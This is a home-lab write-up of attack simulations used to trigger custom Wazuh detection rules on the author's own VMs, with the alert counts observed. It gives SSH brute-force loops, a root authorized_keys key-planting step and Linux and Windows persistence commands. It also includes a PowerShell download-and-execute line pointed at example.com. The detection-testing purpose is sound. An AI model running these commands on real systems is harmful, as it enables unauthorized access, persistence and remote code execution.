# Attack Simulations

This is how I trigger each of my custom rules (found in [`rules/`](../rules)) in the lab, using only my own VMs.

## SSH brute force

From Kali, I point a few bad logins at the Ubuntu box, which needs `sshpass` and a real account name in place of `LAB_USER`:

```bash
for i in $(seq 1 6); do
  sshpass -p 'wrong-password' ssh -o StrictHostKeyChecking=no nosuchuser@192.168.160.129
done

for i in $(seq 1 6); do
  sshpass -p 'wrong-password' ssh -o StrictHostKeyChecking=no LAB_USER@192.168.160.129
done
```

The first loop should fire 100502 because the user doesn't exist, while the second should fire 100503 since it's a real user with a wrong password.

In the run shown in my dashboard screenshots the source is `127.0.0.1`, so those attempts came from the Ubuntu machine itself rather than from Kali.

## Logging in as root

This one covers two rules, and it starts with a throwaway key that I create on Kali:

```bash
ssh-keygen -t ed25519 -f ~/.ssh/wazuh_lab -N '' -C wazuh-lab
cat ~/.ssh/wazuh_lab.pub
```

Then I add the public key to root's `authorized_keys` on Ubuntu, which should fire 100507 as long as file integrity monitoring is watching `/root/.ssh`:

```bash
sudo mkdir -p -m 700 /root/.ssh
echo 'PASTE_PUBLIC_KEY_HERE' | sudo tee -a /root/.ssh/authorized_keys
```

Finally I go back to Kali and log in with that key, which should fire 100504:

```bash
ssh -i ~/.ssh/wazuh_lab root@192.168.160.129 exit
```

## Other Linux tests

All of these run on the Ubuntu endpoint:

```bash
# become root with sudo (100501)
sudo whoami

# create a user (100505)
sudo useradd -m wazuhlab_test

# drop a file in cron.d (100506)
echo '# wazuh lab test' | sudo tee /etc/cron.d/wazuh_lab_test

# add a systemd unit (100508)
printf '[Service]\nExecStart=/bin/true\n' | sudo tee /etc/systemd/system/wazuh-lab-test.service

# download something with curl and wget (100509)
curl -s https://example.com -o /dev/null
wget -q https://example.com -O /dev/null

# touch a sensitive file (100510)
sudo touch /etc/passwd
```

## Windows tests

These run on the Windows endpoint, in PowerShell as Administrator:

```powershell
# create a local account, it will ask for a password (100401)
net user WazuhLab_test * /add

# make it an administrator (100402)
net localgroup Administrators WazuhLab_test /add

# download-and-execute pattern (100403)
powershell.exe -NoProfile -Command "IEX (New-Object Net.WebClient).DownloadString('https://example.com')"

# create a scheduled task (100404)
schtasks /create /tn WazuhLabTask_test /tr "cmd.exe /c exit" /sc once /st 23:59

# install a service (100405)
sc.exe create WazuhLabSvc_test binPath= "C:\Windows\System32\cmd.exe /c exit" start= demand
```

The PowerShell command throws an error because `example.com` returns a web page instead of a script, but that's fine since the rule only looks at the command line.

## What I saw

On Windows all five rules fired, with three alerts for account creation (100401) and one for each of the others.

On Ubuntu, sudo was by far the noisiest with 19 alerts, followed by the invalid-user brute force with 10, while the other rules had only one or two each and 100507 didn't show up at all.
